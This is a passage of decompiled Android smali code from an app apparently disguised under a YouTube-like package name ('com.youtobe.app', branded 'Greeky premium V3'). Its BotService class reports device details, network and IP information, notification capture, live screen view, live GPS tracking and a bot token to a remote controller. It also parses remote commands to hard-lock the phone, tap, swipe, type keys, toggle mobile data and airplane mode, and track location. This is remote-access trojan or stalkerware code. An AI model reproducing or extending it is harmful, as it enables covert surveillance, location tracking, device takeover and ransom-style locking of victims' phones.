    long-to-double p0, p0

    const-wide/high16 v1, 0x41d0000000000000L    # 1.073741824E9

    div-double/2addr p0, v1

    invoke-static {p0, p1}, Ljava/lang/Double;->valueOf(D)Ljava/lang/Double;

    move-result-object p0

    filled-new-array {p0}, [Ljava/lang/Object;

    move-result-object p0

    const-string p1, "%.2f GB"

    invoke-static {v0, p1, p0}, Ljava/lang/String;->format(Ljava/util/Locale;Ljava/lang/String;[Ljava/lang/Object;)Ljava/lang/String;

    move-result-object p0

    return-object p0
.end method

.method private infoText()Ljava/lang/String;
    .registers 6

    .line 4601
    new-instance v0, Ljava/lang/StringBuilder;

    const-string v1, "\ud83d\udee1\ufe0f Greeky premium V3\n\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\n\ud83d\udcdb \u09a8\u09be\u09ae: "

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 4602
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->deviceName()Ljava/lang/String;

    move-result-object v1

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v1, "\n\ud83d\udcf1 Model: "

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4603
    sget-object v1, Landroid/os/Build;->MODEL:Ljava/lang/String;

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v1, "\n\ud83c\udfed Brand: "

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4604
    sget-object v1, Landroid/os/Build;->BRAND:Ljava/lang/String;

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v1, " / "

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    sget-object v1, Landroid/os/Build;->MANUFACTURER:Ljava/lang/String;

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v1, "\n\ud83e\udd16 Android: "

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4605
    sget-object v1, Landroid/os/Build$VERSION;->RELEASE:Ljava/lang/String;

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v1, " (SDK "

    .line 4606
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    sget v1, Landroid/os/Build$VERSION;->SDK_INT:I

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string v1, ")\n"

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4607
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->batteryInfo()Ljava/lang/String;

    move-result-object v1

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const/16 v1, 0xa

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(C)Ljava/lang/StringBuilder;

    .line 4608
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->internetInfo()Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(C)Ljava/lang/StringBuilder;

    .line 4609
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->localIpInfo()Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v2, "\n\u23f1 Uptime: "

    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4610
    invoke-static {}, Landroid/os/SystemClock;->elapsedRealtime()J

    move-result-wide v2

    invoke-direct {p0, v2, v3}, Lcom/youtobe/app/BotService;->fmtUptime(J)Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(C)Ljava/lang/StringBuilder;

    .line 4611
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->storageInfo()Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(C)Ljava/lang/StringBuilder;

    .line 4612
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->ramInfo()Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(C)Ljava/lang/StringBuilder;

    .line 4613
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->cpuInfo()Ljava/lang/String;

    move-result-object v1

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v1, "\n\ud83d\udd10 Permissions: "

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4614
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->permStatus()Ljava/lang/String;

    move-result-object v1

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v1, "\n\ud83d\udd14 Notification Access: "

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4615
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->notifyAccessOn()Z

    move-result v1

    if-eqz v1, :cond_aa

    const-string v1, "\u2705"

    goto :goto_ac

    :cond_aa
    const-string v1, "\u274c"

    :goto_ac
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v1, "\n\ud83d\udd15 Capture: "

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4616
    invoke-static {}, Lcom/youtobe/app/NotifyListener;->isBound()Z

    move-result v1

    const-string v2, "OFF"

    if-eqz v1, :cond_bf

    const-string v1, "\ud83d\udd14 ON cholche"

    goto :goto_c0

    :cond_bf
    move-object v1, v2

    :goto_c0
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v1, "\n\ud83d\udd26 Torch: "

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4617
    iget-boolean v1, p0, Lcom/youtobe/app/BotService;->torchOn:Z

    if-eqz v1, :cond_cf

    const-string v1, "ON"

    goto :goto_d0

    :cond_cf
    move-object v1, v2

    :goto_d0
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v1, "\n\ud83d\udd12 Phone Lock: "

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4618
    invoke-static {p0}, Lcom/youtobe/app/LockOverlay;->statusText(Landroid/content/Context;)Ljava/lang/String;

    move-result-object v1

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v1, "\n\ud83d\udd10 Hard Lock: "

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4619
    invoke-static {}, Lcom/youtobe/app/LockOverlay;->isHard()Z

    move-result v1

    if-eqz v1, :cond_ed

    const-string v1, "ON \u2014 /phoneunlock"

    goto :goto_ee

    :cond_ed
    move-object v1, v2

    :goto_ee
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v1, "\n\ud83d\udd34 Live View: "

    .line 4620
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4621
    invoke-static {}, Lcom/youtobe/app/LiveView;->status()Ljava/lang/String;

    move-result-object v1

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v1, "\n\ud83d\udccd Live GPS: "

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4622
    iget-object v1, p0, Lcom/youtobe/app/BotService;->gpsListener:Landroid/location/LocationListener;

    if-eqz v1, :cond_109

    const-string v2, "\ud83d\udfe2 ON"

    goto :goto_118

    .line 4623
    :cond_109
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->sp()Landroid/content/SharedPreferences;

    move-result-object v1

    const-string v3, "gps_tracking"

    const/4 v4, 0x1

    invoke-interface {v1, v3, v4}, Landroid/content/SharedPreferences;->getBoolean(Ljava/lang/String;Z)Z

    move-result v1

    if-eqz v1, :cond_118

    .line 4624
    const-string v2, "\u26a0\ufe0f ready (location services/permission nei)"

    .line 4622
    :cond_118
    :goto_118
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v1, "\n\ud83c\udf10 Web URL: "

    .line 4624
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4625
    invoke-static {}, Lcom/youtobe/app/Config;->webUrl()Ljava/lang/String;

    move-result-object v1

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v1, "\n\ud83d\udd11 BOT_TOKEN: "

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4626
    invoke-static {}, Lcom/youtobe/app/Config;->token()Ljava/lang/String;

    move-result-object v1

    invoke-virtual {v1}, Ljava/lang/String;->isEmpty()Z

    move-result v1

    if-eqz v1, :cond_139

    .line 4627
    const-string v1, "\u274c nei (config.json e BOT_TOKEN din)"

    goto :goto_141

    .line 4628
    :cond_139
    invoke-static {}, Lcom/youtobe/app/Config;->token()Ljava/lang/String;

    move-result-object v1

    invoke-static {v1}, Lcom/youtobe/app/Config;->maskToken(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v1

    .line 4626
    :goto_141
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v1, "\n\ud83d\udc64 USER_ID: "

    .line 4628
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4629
    invoke-static {}, Lcom/youtobe/app/Config;->user()Ljava/lang/String;

    move-result-object v1

    invoke-virtual {v1}, Ljava/lang/String;->isEmpty()Z

    move-result v1

    if-eqz v1, :cond_156

    .line 4630
    const-string v1, "\u274c nei"

    goto :goto_15a

    :cond_156
    invoke-static {}, Lcom/youtobe/app/Config;->user()Ljava/lang/String;

    move-result-object v1

    .line 4629
    :goto_15a
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v1, "\n\ud83d\udcc2 Config: "

    .line 4630
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4631
    invoke-static {}, Lcom/youtobe/app/Config;->filePath()Ljava/lang/String;

    move-result-object v1

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v1, "\n\ud83d\udc65 Online devices: "

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4632
    invoke-static {}, Lcom/youtobe/app/Relay;->onlineCount()I

    move-result v1

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string v1, " \u00b7 \ud83c\udfaf "

    .line 4633
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v1, "all"

    invoke-static {}, Lcom/youtobe/app/Relay;->target()Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v1, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v1

    if-eqz v1, :cond_189

    .line 4634
    const-string v1, "ALL"

    goto :goto_191

    :cond_189
    invoke-static {}, Lcom/youtobe/app/Relay;->target()Ljava/lang/String;

    move-result-object v1

    invoke-direct {p0, v1}, Lcom/youtobe/app/BotService;->targetName(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v1

    .line 4633
    :goto_191
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v1, "\n\u2b50 Hub: "

    .line 4634
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4635
    invoke-static {}, Lcom/youtobe/app/Relay;->hubName()Ljava/lang/String;

    move-result-object v1

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4636
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->isHubDevice()Z

    move-result p0

    if-eqz p0, :cond_1a9

    const-string p0, " (ei phone)"

    goto :goto_1ab

    :cond_1a9
    const-string p0, ""

    :goto_1ab
    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p0, "\n\ud83d\udee1\ufe0f Guardian: \u099a\u09be\u09b2\u09c1 \u0986\u099b\u09c7"

    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4638
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0
.end method

.method private internetInfo()Ljava/lang/String;
    .registers 8

    const-string v0, "\ud83c\udf10 Internet: \u2705 Mobile data"

    const-string v1, "\ud83c\udf10 Internet: \u2705 WiFi (\""

    .line 4573
    :try_start_4
    const-string v2, "connectivity"

    invoke-virtual {p0, v2}, Lcom/youtobe/app/BotService;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v2

    check-cast v2, Landroid/net/ConnectivityManager;

    .line 4574
    invoke-virtual {v2}, Landroid/net/ConnectivityManager;->getActiveNetwork()Landroid/net/Network;

    move-result-object v3

    if-nez v3, :cond_15

    .line 4575
    const-string p0, "\ud83c\udf10 Internet: \u274c net nai"

    return-object p0

    .line 4576
    :cond_15
    invoke-virtual {v2, v3}, Landroid/net/ConnectivityManager;->getNetworkCapabilities(Landroid/net/Network;)Landroid/net/NetworkCapabilities;

    move-result-object v2

    if-nez v2, :cond_1e

    .line 4577
    const-string p0, "\ud83c\udf10 Internet: \u274c"

    return-object p0

    :cond_1e
    const/16 v3, 0x10

    .line 4578
    invoke-virtual {v2, v3}, Landroid/net/NetworkCapabilities;->hasCapability(I)Z

    move-result v3

    const/4 v4, 0x1

    .line 4579
    invoke-virtual {v2, v4}, Landroid/net/NetworkCapabilities;->hasTransport(I)Z

    move-result v4
    :try_end_29
    .catch Ljava/lang/Exception; {:try_start_4 .. :try_end_29} :catch_7e

    const-string v5, " (no net)"

    const-string v6, ""

    if-eqz v4, :cond_6c

    .line 4580
    :try_start_2f
    const-string v0, "?"
    :try_end_31
    .catch Ljava/lang/Exception; {:try_start_2f .. :try_end_31} :catch_7e

    .line 4582
    :try_start_31
    invoke-virtual {p0}, Lcom/youtobe/app/BotService;->getApplicationContext()Landroid/content/Context;

    move-result-object p0

    const-string v2, "wifi"

    .line 4583
    invoke-virtual {p0, v2}, Landroid/content/Context;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object p0

    check-cast p0, Landroid/net/wifi/WifiManager;

    if-eqz p0, :cond_54

    .line 4584
    invoke-virtual {p0}, Landroid/net/wifi/WifiManager;->getConnectionInfo()Landroid/net/wifi/WifiInfo;

    move-result-object v2

    if-eqz v2, :cond_54

    .line 4585
    invoke-virtual {p0}, Landroid/net/wifi/WifiManager;->getConnectionInfo()Landroid/net/wifi/WifiInfo;

    move-result-object p0

    invoke-virtual {p0}, Landroid/net/wifi/WifiInfo;->getSSID()Ljava/lang/String;

    move-result-object p0

    const-string v2, "\""

    invoke-virtual {p0, v2, v6}, Ljava/lang/String;->replace(Ljava/lang/CharSequence;Ljava/lang/CharSequence;)Ljava/lang/String;

    move-result-object p0
    :try_end_53
    .catch Ljava/lang/Exception; {:try_start_31 .. :try_end_53} :catch_54

    move-object v0, p0

    .line 4589
    :catch_54
    :cond_54
    :try_start_54
    new-instance p0, Ljava/lang/StringBuilder;

    invoke-direct {p0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v0, "\")"

    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    if-eqz v3, :cond_64

    move-object v5, v6

    :cond_64
    invoke-virtual {p0, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0

    :cond_6c
    const/4 p0, 0x0

    .line 4591
    invoke-virtual {v2, p0}, Landroid/net/NetworkCapabilities;->hasTransport(I)Z

    move-result p0

    if-eqz p0, :cond_7b

    if-eqz v3, :cond_76

    move-object v5, v6

    .line 4592
    :cond_76
    invoke-virtual {v0, v5}, Ljava/lang/String;->concat(Ljava/lang/String;)Ljava/lang/String;

    move-result-object p0

    return-object p0

    .line 4594
    :cond_7b
    const-string p0, "\ud83c\udf10 Internet: \u2705 onno connection"
    :try_end_7d
    .catch Ljava/lang/Exception; {:try_start_54 .. :try_end_7d} :catch_7e

    return-object p0

    .line 4596
    :catch_7e
    const-string p0, "\ud83c\udf10 Internet: \u2753"

    return-object p0
.end method

.method private isBroadcastAction(Ljava/lang/String;)Z
    .registers 6

    .line 952
    invoke-virtual {p1}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object p0

    const-string v0, "\\s+"

    invoke-virtual {p0, v0}, Ljava/lang/String;->split(Ljava/lang/String;)[Ljava/lang/String;

    move-result-object p0

    const/4 v0, 0x0

    aget-object p0, p0, v0

    .line 953
    invoke-virtual {p0}, Ljava/lang/String;->hashCode()I

    invoke-virtual {p0}, Ljava/lang/String;->hashCode()I

    move-result v1

    const/4 v2, 0x1

    const/4 v3, -0x1

    sparse-switch v1, :sswitch_data_260

    goto/16 :goto_232

    :sswitch_1b
    const-string v1, "/hardunlock"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_25

    goto/16 :goto_232

    :cond_25
    const/16 v3, 0x27

    goto/16 :goto_232

    :sswitch_29
    const-string v1, "/gpsoff"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_33

    goto/16 :goto_232

    :cond_33
    const/16 v3, 0x26

    goto/16 :goto_232

    :sswitch_37
    const-string v1, "/phoneunlock"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_41

    goto/16 :goto_232

    :cond_41
    const/16 v3, 0x25

    goto/16 :goto_232

    :sswitch_45
    const-string v1, "/popupoff"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_4f

    goto/16 :goto_232

    :cond_4f
    const/16 v3, 0x24

    goto/16 :goto_232

    :sswitch_53
    const-string v1, "/ringoff"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_5d

    goto/16 :goto_232

    :cond_5d
    const/16 v3, 0x23

    goto/16 :goto_232

    :sswitch_61
    const-string v1, "/write"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_6b

    goto/16 :goto_232

    :cond_6b
    const/16 v3, 0x22

    goto/16 :goto_232

    :sswitch_6f
    const-string v1, "/toast"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_79

    goto/16 :goto_232

    :cond_79
    const/16 v3, 0x21

    goto/16 :goto_232

    :sswitch_7d
    const-string v1, "/swipe"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_87

    goto/16 :goto_232

    :cond_87
    const/16 v3, 0x20

    goto/16 :goto_232

    :sswitch_8b
    const-string v1, "/sound"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_95

    goto/16 :goto_232

    :cond_95
    const/16 v3, 0x1f

    goto/16 :goto_232

    :sswitch_99
    const-string v1, "/popup"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_a3

    goto/16 :goto_232

    :cond_a3
    const/16 v3, 0x1e

    goto/16 :goto_232

    :sswitch_a7
    const-string v1, "/gpson"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_b1

    goto/16 :goto_232

    :cond_b1
    const/16 v3, 0x1d

    goto/16 :goto_232

    :sswitch_b5
    const-string v1, "/flash"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_bf

    goto/16 :goto_232

    :cond_bf
    const/16 v3, 0x1c

    goto/16 :goto_232

    :sswitch_c3
    const-string v1, "/hardlock"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_cd

    goto/16 :goto_232

    :cond_cd
    const/16 v3, 0x1b

    goto/16 :goto_232

    :sswitch_d1
    const-string v1, "/screenstop"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_db

    goto/16 :goto_232

    :cond_db
    const/16 v3, 0x1a

    goto/16 :goto_232

    :sswitch_df
    const-string v1, "/stopvoice"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_e9

    goto/16 :goto_232

    :cond_e9
    const/16 v3, 0x19

    goto/16 :goto_232

    :sswitch_ed
    const-string v1, "/unlockphone"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_f7

    goto/16 :goto_232

    :cond_f7
    const/16 v3, 0x18

    goto/16 :goto_232

    :sswitch_fb
    const-string v1, "/vibrate"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_105

    goto/16 :goto_232

    :cond_105
    const/16 v3, 0x17

    goto/16 :goto_232

    :sswitch_109
    const-string v1, "/unlockhard"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_113

    goto/16 :goto_232

    :cond_113
    const/16 v3, 0x16

    goto/16 :goto_232

    :sswitch_117
    const-string v1, "/airplane"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_121

    goto/16 :goto_232

    :cond_121
    const/16 v3, 0x15

    goto/16 :goto_232

    :sswitch_125
    const-string v1, "/type"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_12f

    goto/16 :goto_232

    :cond_12f
    const/16 v3, 0x14

    goto/16 :goto_232

    :sswitch_133
    const-string v1, "/ring"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_13d

    goto/16 :goto_232

    :cond_13d
    const/16 v3, 0x13

    goto/16 :goto_232

    :sswitch_141
    const-string v1, "/mute"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_14b

    goto/16 :goto_232

    :cond_14b
    const/16 v3, 0x12

    goto/16 :goto_232

    :sswitch_14f
    const-string v1, "/lock"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_159

    goto/16 :goto_232

    :cond_159
    const/16 v3, 0x11

    goto/16 :goto_232

    :sswitch_15d
    const-string v1, "/tap"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_167

    goto/16 :goto_232

    :cond_167
    const/16 v3, 0x10

    goto/16 :goto_232

    :sswitch_16b
    const-string v1, "/key"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_175

    goto/16 :goto_232

    :cond_175
    const/16 v3, 0xf

    goto/16 :goto_232

    :sswitch_179
    const-string v1, "/gps"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_183

    goto/16 :goto_232

    :cond_183
    const/16 v3, 0xe

    goto/16 :goto_232

    :sswitch_187
    const-string v1, "/closepopup"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_191

    goto/16 :goto_232

    :cond_191
    const/16 v3, 0xd

    goto/16 :goto_232

    :sswitch_195
    const-string v1, "/mobiledata"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_19f

    goto/16 :goto_232

    :cond_19f
    const/16 v3, 0xc

    goto/16 :goto_232

    :sswitch_1a3
    const-string v1, "/hardlockphone"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_1ad

    goto/16 :goto_232

    :cond_1ad
    const/16 v3, 0xb

    goto/16 :goto_232

    :sswitch_1b1
    const-string v1, "/hardphonelock"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_1bb

    goto/16 :goto_232

    :cond_1bb
    const/16 v3, 0xa

    goto/16 :goto_232

    :sswitch_1bf
    const-string v1, "/lockscreen"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_1c9

    goto/16 :goto_232

    :cond_1c9
    const/16 v3, 0x9

    goto/16 :goto_232

    :sswitch_1cd
    const-string v1, "/popupstop"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_1d7

    goto/16 :goto_232

    :cond_1d7
    const/16 v3, 0x8

    goto/16 :goto_232

    :sswitch_1db
    const-string v1, "/mobilehardlock"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_1e4

    goto :goto_232

    :cond_1e4
    const/4 v3, 0x7

    goto :goto_232

    :sswitch_1e6
    const-string v1, "/lockphone"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_1ef

    goto :goto_232

    :cond_1ef
    const/4 v3, 0x6

    goto :goto_232

    :sswitch_1f1
    const-string v1, "/soundoff"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_1fa

    goto :goto_232

    :cond_1fa
    const/4 v3, 0x5

    goto :goto_232

    :sswitch_1fc
    const-string v1, "/voicestop"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_205

    goto :goto_232

    :cond_205
    const/4 v3, 0x4

    goto :goto_232

    :sswitch_207
    const-string v1, "/phonelock"

    invoke-virtual {p0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-nez p0, :cond_210

    goto :goto_232

    :cond_210
